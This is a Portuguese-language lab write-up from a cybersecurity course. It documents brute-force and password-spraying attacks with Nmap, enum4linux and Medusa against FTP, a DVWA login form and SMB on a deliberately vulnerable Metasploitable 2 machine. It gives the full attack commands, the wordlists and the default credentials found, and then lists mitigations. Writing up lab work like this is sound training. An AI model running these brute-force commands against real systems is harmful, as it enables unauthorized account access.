# Laboratorio-ciberseguranca-ftp-dvwa-smb
Projeto prático de auditoria de segurança utilizando Kali Linux, Nmap e Medusa. Simulação de ataques de força bruta e password spraying em ambiente controlado (Metasploitable 2 e DVWA), com análise de vulnerabilidades, validação de credenciais e recomendações de mitigação.

Neste laboratório, foram utilizados o Kali Linux, a ferramenta Medusa e a máquina virtual Metasploitable 2 para simular ataques contra serviços FTP, formulários web (DVWA) e SMB, documentando os procedimentos, resultados e possíveis medidas de mitigação.

---

## 📋 Índice

1. [Sobre o Projeto](#-sobre-o-projeto)
2. [Ambiente de Laboratório](#-ambiente-de-laboratório)
3. [Ferramentas Utilizadas](#-ferramentas-utilizadas)
4. [Identificação do Alvo](#-identificação-do-alvo)
5. [Varredura de Rede com Nmap](#-varredura-de-rede-com-nmap)
6. [Criação das Wordlists](#-criação-das-wordlists)
7. [Ataque 1 — Força Bruta em FTP](#-ataque-1--força-bruta-em-ftp)
8. [Ataque 2 — Força Bruta em Formulário Web (DVWA)](#-ataque-2--força-bruta-em-formulário-web-dvwa)
9. [Ataque 3 — Força Bruta em SMB](#-ataque-3--força-bruta-em-smb)
10. [Resumo dos Resultados](#-resumo-dos-resultados)
11. [Medidas de Mitigação](#-medidas-de-mitigação)
12. [Conclusão e Aprendizados](#-conclusão-e-aprendizados)
13. [Estrutura do Repositório](#-estrutura-do-repositório)
14. [Referências](#-referências)

---

## 🎯 Sobre o Projeto

O objetivo deste projeto é demonstrar como ataques de força bruta podem explorar serviços de rede e aplicações web que possuem mecanismos de autenticação vulneráveis ou senhas fracas.

Durante o laboratório, foram desenvolvidos três cenários de testes:

- FTP: Utilização do Medusa para testar combinações de usuários e senhas contra o serviço FTP.
- Formulário Web (DVWA): Automação de tentativas de autenticação na página de login da aplicação.
- SMB: Enumeração de usuários e testes automatizados de credenciais utilizando o protocolo SMB.

Além da execução dos testes, foram realizadas validações manuais das credenciais encontradas, permitindo confirmar os resultados obtidos pelas ferramentas.

O projeto também apresenta recomendações de segurança para reduzir os riscos relacionados a ataques de força bruta.

> ⚠️ Aviso Legal: Todos os testes descritos neste projeto possuem finalidade exclusivamente educacional e devem ser realizados somente em ambientes próprios, isolados ou com autorização expressa. A execução de ataques contra sistemas de terceiros sem autorização pode configurar crime. O laboratório utiliza uma máquina propositalmente vulnerável para fins de aprendizado.

---

## 🖥️ Ambiente de Laboratório

Para a execução do projeto, foi utilizado um ambiente de laboratório com Kali Linux e Metasploitable 2, seguindo a proposta do desafio da DIO.

### Arquitetura do laboratório

| Máquina          | Sistema          | Função                                       |
| ---------------- | ---------------- | -------------------------------------------- |
| Máquina atacante | Kali Linux       | Execução das ferramentas de análise e testes |
| Máquina alvo     | Metasploitable 2 | Ambiente propositalmente vulnerável          |

**Configuração do alvo:**

| Informação          | Valor            |
| ------------------- | ---------------- |
| Nome da máquina     | Metasploitable 2 |
| Endereço IP         | `192.168.0.38`   |
| Serviços analisados | FTP, HTTP e SMB  |
| Aplicação web       | DVWA             |

**Virtualização:** VirtualBox.

**Rede:** recomenda-se utilizar uma rede Host-Only ou outra configuração isolada, conforme as orientações do desafio da DIO.

---

## 🛠️ Ferramentas Utilizadas

| Ferramenta | Versão                              | Finalidade                                   |
| ---------- | ----------------------------------- | -------------------------------------------- |
| Kali Linux | 2026.3                              | Sistema operacional utilizado no laboratório |
| Nmap       | 7.991 (conforme ambiente informado) | Identificação de portas, serviços e versões  |
| Medusa     | 2.3                                 | Automação de testes de autenticação          |
| enum4linux | 1.14                                | Enumeração de usuários e informações SMB     |
| FTP Client | Não especificada                    | Validação das credenciais FTP                |
| SMBClient  | Não especificada                    | Validação do acesso SMB                      |

### Por que utilizar o Medusa?

O Medusa é uma ferramenta de auditoria de autenticação que permite realizar testes automatizados utilizando diferentes módulos e protocolos.

Entre os serviços suportados estão:

- FTP
- SSH
- SMB
- HTTP
- MySQL

Sua arquitetura permite executar múltiplas tentativas simultaneamente, utilizando threads para otimizar o processo.

**Sintaxe básica:**

```bash
medusa -h <IP_ALVO> -U <USUARIOS> -P <SENHAS> -M <MODULO> -t <THREADS>
```

| Parâmetro | Descrição                          |
| --------- | ---------------------------------- |
| `-h`      | Endereço IP do alvo                |
| `-U`      | Arquivo contendo usuários          |
| `-P`      | Arquivo contendo senhas            |
| `-M`      | Módulo do serviço que será testado |
| `-t`      | Quantidade de threads utilizadas   |
| `-p`      | Senha única para os testes         |

---

## 🔎 Identificação do Alvo

**Etapa 1 — Identificando a máquina vulnerável**

Inicialmente, foi identificada a máquina Metasploitable 2 que seria utilizada como alvo dos testes.

O endereço IP identificado foi:

```text
192.168.0.38
```

A identificação do endereço IP é importante para direcionar corretamente as ferramentas de análise e os testes de autenticação.

**Evidência:**



---

## 🔍 Varredura de Rede com Nmap

**Etapa 2 — Identificação de portas e serviços**

Após identificar o endereço IP do alvo, foi utilizada a ferramenta Nmap para realizar o reconhecimento dos serviços disponíveis.

### Identificação de serviços e versões

```bash
nmap -sV 192.168.0.38
```

O parâmetro `-sV` permite identificar os serviços e suas respectivas versões nas portas encontradas.

Essa etapa é importante para compreender quais serviços estão ativos e quais poderão ser utilizados nos testes seguintes.

### Identificação do sistema operacional

bash
nmap -O 192.168.0.38
```

O parâmetro `-O` permite realizar a identificação do sistema operacional do host alvo por meio de técnicas de fingerprinting.

### Resultado

A varredura forneceu informações sobre os serviços disponíveis na máquina Metasploitable 2, permitindo direcionar os testes para os serviços FTP, HTTP e SMB.

**Evidência:**

Arquivo com o resultado da enumeração:

`Enum_nmap.txt`

---

## 📝 Criação das Wordlists

**Etapa 3 — Preparação das listas de usuários e senhas**

Após identificar os serviços disponíveis, foram criadas listas de usuários e senhas para utilização nos testes automatizados com o Medusa.

As wordlists são arquivos de texto que armazenam possíveis credenciais utilizadas durante os testes de autenticação.

### 1. Criação da lista de usuários — Users.txt

Comando utilizado:

```bash
echo -e "admin\nmsfadmin\nuser\nroot" > Users.txt
```

Conteúdo:

```text
admin
msfadmin
user
root
```

**Evidência:**



### 2. Criação da lista de senhas — Pass.txt

Comando utilizado:

```bash
echo -e "password\n123456\nqwerty\nmsfadmin" > Pass.txt
```

Conteúdo:

```text
password
123456
qwerty
msfadmin
```

**Evidência:**



> **Observação:** Foram utilizadas listas simples e direcionadas ao ambiente de laboratório, permitindo demonstrar o funcionamento dos ataques sem a necessidade de grandes bases de credenciais.

---

## 🔓 Ataque 1 — Força Bruta em FTP

**Etapa 4 — Testando credenciais no serviço FTP**

O FTP (File Transfer Protocol) é um protocolo utilizado para transferência de arquivos entre máquinas.

Durante a análise do alvo, foi identificado que o serviço FTP estava disponível. Dessa forma, foi realizado um teste de força bruta utilizando o Medusa.

### Execução do ataque

Comando utilizado:

```bash
medusa -h 192.168.0.38 -U Users.txt -P Pass.txt -M ftp -t 6
```

### Entendendo o comando

| Parâmetro         | Função                            |
| ----------------- | --------------------------------- |
| `-h 192.168.0.38` | Define o endereço IP do alvo      |
| `-U Users.txt`    | Utiliza a lista de usuários       |
| `-P Pass.txt`     | Utiliza a lista de senhas         |
| `-M ftp`          | Seleciona o módulo FTP            |
| `-t 6`            | Executa até 6 threads simultâneas |

O Medusa realizou testes utilizando as combinações disponíveis nas duas wordlists.

### Resultado encontrado

Durante a execução, foi identificada uma combinação válida:

```text
Login: msfadmin
Senha: msfadmin
```

### Validação das credenciais

Para confirmar o resultado, foi realizado um acesso manual ao serviço FTP.

Comando:

```bash
ftp 192.168.0.38
```

Credenciais utilizadas:

```text
Login: msfadmin
Senha: msfadmin
```

Resultado:

```text
Login successful
```
A autenticação foi realizada com sucesso, confirmando que as credenciais encontradas pelo Medusa eram válidas para o serviço FTP.

\</details>

**Conclusão do teste:** foi possível identificar uma credencial válida utilizando uma wordlist simples, demonstrando o risco associado à utilização de senhas fracas ou iguais ao nome do usuário.

---

## 🌐 Ataque 2 — Força Bruta em Formulário Web (DVWA)

**Etapa 6 — Testando autenticação em aplicação web**

O DVWA (Damn Vulnerable Web Application) é uma aplicação web propositalmente vulnerável, desenvolvida para estudos e treinamentos em segurança da informação.

Neste cenário, foi realizado um teste automatizado no formulário de autenticação da aplicação.

### Página alvo

```text
http://192.168.0.38/dvwa/login.php
```

### Execução do ataque

Foi utilizado o módulo `web-form` do Medusa para automatizar as tentativas de autenticação por meio de requisições HTTP.

Comando utilizado:

```bash
medusa -h 192.168.0.38 -U Users.txt -P Pass.txt -M web-form \
-m FORM:"/dvwa/login.php" \
-m DENY-SIGNAL:"Login failed" \
-m FORM-DATA:"post?username=&password=&Login" -t 6
```

### Entendendo os parâmetros

| Parâmetro     | Função                                              |
| ------------- | --------------------------------------------------- |
| `-h`          | Define o endereço IP do alvo                        |
| `-U`          | Lista de usuários                                   |
| `-P`          | Lista de senhas                                     |
| `-M web-form` | Seleciona o módulo de formulário web                |
| `FORM`        | Informa o caminho do formulário                     |
| `DENY-SIGNAL` | Define a mensagem utilizada para identificar falhas |
| `FORM-DATA`   | Define os dados enviados na requisição POST         |
| `-t 6`        | Define a quantidade de threads                      |

### Resultado encontrado

Após a execução, foram identificadas as seguintes credenciais:

```text
Login: admin
Senha: password
```

Resultado:

```text
Login successful
```

**Conclusão do teste:** foi demonstrado como a ausência de mecanismos adequados de proteção em formulários de autenticação pode permitir tentativas automatizadas de descoberta de senhas.

> **Observação técnica:** o funcionamento do módulo `web-form` depende da sintaxe aceita pela versão instalada do Medusa e da resposta da aplicação. O resultado deve ser sempre confirmado por meio de uma autenticação válida na interface web.

---

## 🖧 Ataque 3 — Força Bruta em SMB

**Etapa 7 — Enumeração de usuários e teste de credenciais**

O SMB (Server Message Block) é um protocolo utilizado para compartilhamento de arquivos, pastas e recursos em redes.

Neste cenário, foi utilizada a ferramenta enum4linux para coletar informações sobre usuários disponíveis no serviço SMB da máquina alvo.

### 1. Enumeração de usuários

Comando utilizado:

```bash
enum4linux -A 192.168.0.38 | tee enum4_output.txt
```

O parâmetro `-A` solicita uma enumeração mais abrangente das informações disponibilizadas pelo serviço SMB.

O comando `tee` permite visualizar o resultado no terminal e salvar as informações no arquivo `enum4_output.txt`.

### 2. Criação da lista de usuários SMB

Após a enumeração, foi criada uma lista específica de usuários para os testes.

Comando:

```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
```

Conteúdo:

```text
user
msfadmin
service
```

### 3. Execução do ataque

Com a lista de usuários preparada, foi utilizado o Medusa para testar as credenciais contra o serviço SMB.

Comando utilizado:

```bash
medusa -h 192.168.0.38 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

### Entendendo os parâmetros

| Parâmetro  | Função                                                        |
| ---------- | ------------------------------------------------------------- |
| `-h`       | Endereço IP do alvo                                           |
| `-U`       | Lista de usuários SMB                                         |
| `-P`       | Arquivo contendo as senhas utilizadas                         |
| `-M smbnt` | Módulo de autenticação SMB/NTLM                               |
| `-t 2`     | Quantidade de threads                                         |
| `-T 50`    | Limite de tentativas/hosts conforme a implementação do Medusa |

### Resultado encontrado

Durante os testes, foi identificada a seguinte credencial:

```text
Login: msfadmin
Senha: msfadmin
```

### 4. Validação das credenciais SMB

Para confirmar o acesso, foi utilizado o cliente SMB.

Comando:

```bash
smbclient -L //192.168.0.38 -U msfadmin
```

Senha:

```text
msfadmin
```

Resultado:

```text
Login successful
```

**Conclusão do teste:** as credenciais encontradas foram aceitas pelo serviço SMB, confirmando a possibilidade de autenticação com uma senha fraca.

> **Observação:** o password spraying propriamente dito consiste em testar uma senha ou um pequeno conjunto de senhas contra vários usuários. Como o comando apresentado utiliza um arquivo de senhas (`-P`), a classificação exata da técnica depende do conteúdo de `senhas_spray.txt`. Caso contenha apenas uma senha, o teste caracteriza password spraying.

---

## 📊 Resumo dos Resultados

Durante o laboratório, foram realizados três cenários de testes, utilizando o Medusa e ferramentas auxiliares para identificar e validar credenciais.

| Nº | Serviço     | Ferramenta          | Técnica                           | Credencial encontrada |
| -- | ----------- | ------------------- | --------------------------------- | --------------------- |
| 1  | FTP         | Medusa              | Força bruta                       | msfadmin / msfadmin   |
| 2  | HTTP / DVWA | Medusa              | Força bruta em formulário         | admin / password      |
| 3  | SMB         | enum4linux + Medusa | Teste automatizado de credenciais | msfadmin / msfadmin   |

### Resultados obtidos

- **FTP:** autenticação realizada com sucesso.
- **DVWA:** credenciais válidas identificadas no formulário web.
- **SMB:** autenticação confirmada utilizando o SMBClient.

Os resultados demonstram como a utilização de senhas previsíveis ou padrões pode comprometer diferentes serviços de uma infraestrutura.

---

## 🛡️ Medidas de Prevenção ou Mitigação

Os testes realizados demonstram a importância de implementar mecanismos de proteção contra tentativas automatizadas de autenticação.

A seguir, algumas recomendações que podem ser aplicadas em ambientes corporativos.

### 🔒 1. Proteção contra força bruta

- Implementar políticas de bloqueio temporário após múltiplas tentativas malsucedidas.
- Utilizar autenticação multifator (MFA).
- Exigir senhas fortes e exclusivas.
- Eigir troca de senhas após determinados períodos.
- Implementar mecanismos de limitação de tentativas (Rate Limiting).
- Monitorar logs de autenticação.
- Configurar alertas para comportamentos suspeitos.

### 🔒 2. Segurança em FTP

- Evitar a utilização de FTP tradicional, pois ele transmite credenciais sem criptografia.
- Priorizar SFTP ou FTPS.
- Desabilitar autenticação anônima quando não for necessária.
- Restringir o acesso ao serviço por meio de regras de firewall.
- Utilizar senhas fortes e autenticação adequada.

### 🔒 3. Segurança em aplicações Web

- Implementar CAPTCHA em formulários de autenticação.
- Utilizar Rate Limiting para limitar tentativas de login.
- Implementar autenticação multifator.
- Evitar mensagens de erro que permitam identificar usuários válidos.
- Monitorar tentativas repetidas de autenticação.
- Utilizar um Web Application Firewall (WAF).

### 🔒 4. Segurança em SMB

- Desabilitar sessões anônimas quando não forem necessárias.
- Restringir o acesso às portas 139 e 445 por meio de firewall.
- Desabilitar SMBv1.
- Utilizar versões atualizadas do Samba.
- Evitar exposição do SMB diretamente à internet.
- Aplicar o princípio do menor privilégio aos usuários.

### 🔒 5. Monitoramento e detecção

Algumas ferramentas que podem auxiliar na identificação e prevenção de ataques:

| Ferramenta | Finalidade                                           |
| ---------- | ---------------------------------------------------- |
| Fail2ban   | Bloqueio automático de IPs após tentativas suspeitas |
| Wazuh      | Monitoramento e análise de eventos de segurança      |
| Suricata   | Detecção e prevenção de ameaças na rede              |
| Snort      | Sistema de detecção e prevenção de intrusões         |

### 🔒 6. Inteligência Artificial na Segurança Cibernética

Implementar soluções de Inteligência Artificial (IA) e Machine Learning para analisar padrões de autenticação e identificar comportamentos suspeitos.

Utilizar IA para detectar tentativas anormais de login, ataques de força bruta e acessos fora do padrão habitual.

Automatizar alertas e respostas a possíveis ameaças, permitindo uma atuação mais rápida da equipe de segurança.

A IA pode contribuir para uma estratégia de segurança mais proativa, identificando ameaças em tempo real e auxiliando na prevenção de ataques antes que comprometam os sistemas.


## 🎓 Conclusão do laboratório

Este exercício permitiu compreender, na prática, como funcionam os ataques de força bruta em diferentes serviços de rede e aplicações web.

Durante o desenvolvimento do projeto, foi possível aplicar conceitos de reconhecimento, enumeração de serviços, criação de wordlists, automação de tentativas de autenticação e validação de credenciais.

### Principais aprendizados

- **Nmap:** utilização da ferramenta para identificar serviços, portas e versões disponíveis em uma máquina alvo.
- **Medusa:** compreensão do funcionamento de ataques automatizados de força bruta em diferentes protocolos.
- **Wordlists:** criação de listas personalizadas de usuários e senhas para testes controlados.
- **FTP:** identificação de credenciais fracas e validação de acesso ao serviço.
- **DVWA:** compreensão dos riscos relacionados à ausência de mecanismos de proteção em formulários web.
- **SMB:** utilização do enum4linux para coletar informações sobre usuários e posterior validação de credenciais.
- **Mitigação:** identificação de medidas que podem reduzir a exposição a ataques de força bruta.

### Considerações finais

Um dos principais pontos observados durante os testes foi que senhas simples e previsíveis podem representar um risco significativo para a segurança de uma infraestrutura.

O laboratório reforçou a importância de utilizar senhas fortes, implementar autenticação multifator, monitorar tentativas de acesso e manter os serviços devidamente configurados.

Além do conhecimento técnico sobre ferramentas de segurança ofensiva, o projeto contribuiu para desenvolver habilidades de documentação técnica e organização de evidências, utilizando o GitHub como ferramenta de portfólio profissional.

---

## 📁 Estrutura do Repositório

Sugestão de organização dos arquivos no GitHub:

```text
laboratorio-ciberseguranca-ftp-dvwa-smb/
│
├── README.md
│
├── Imagens/
│   ├── 01.Metasploitable-IP-alvo.png
│   ├── 02.Wordlist password.png
│   ├── 03.Wordlist users.png
│   ├── 04.Ataque Brute Force ftp.png
│   ├── 05.Verificação de acesso ftp.png
│   ├── 06.Pagina DVWA.png
│   ├── 07.Ataque web-form dvwa.png
│   ├── 08.Acesso dvwa.png
│   ├── 09.Ataque e validaçãõ de credenciais smb.png
│   └── IP Alvo - Metasploitable.png
│
├── Scripts/
│   ├── Enum_nmap.txt
│   ├── Etapa_de_unumeração.txt
│   ├── Pass.txt
│   ├── senhas_spray.txt
│   ├── smb_users.txt
│   └── Users.txt

---

## 📚 Referências

Materiais utilizados como referência para o desenvolvimento do projeto:

- [Kali Linux — Site Oficial](https://www.kali.org/)
- [DVWA — Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Medusa — Documentação Oficial](http://www.foofus.net/jmk/medusa/medusa.html)
- [Nmap — Manual Oficial](https://nmap.org/book/)
- [GitHub Quick Start — DIO](https://github.com/digitalinnovationone/github-quickstart)
- [Documentação do GitHub](https://docs.github.com/)
- [GitHub Markdown — Guia Oficial](https://docs.github.com/pt/get-started/writing-on-github/getting-started-with-writing-and-formatting-on-github/basic-writing-and-formatting-syntax)

---

**Desenvolvido para fins educacionais como parte do desafio de Cibersegurança da Digital Innovation One (DIO).**

🔐 *Conhecimento, prática e conscientização são fundamentais para construir ambientes digitais mais seguros.*
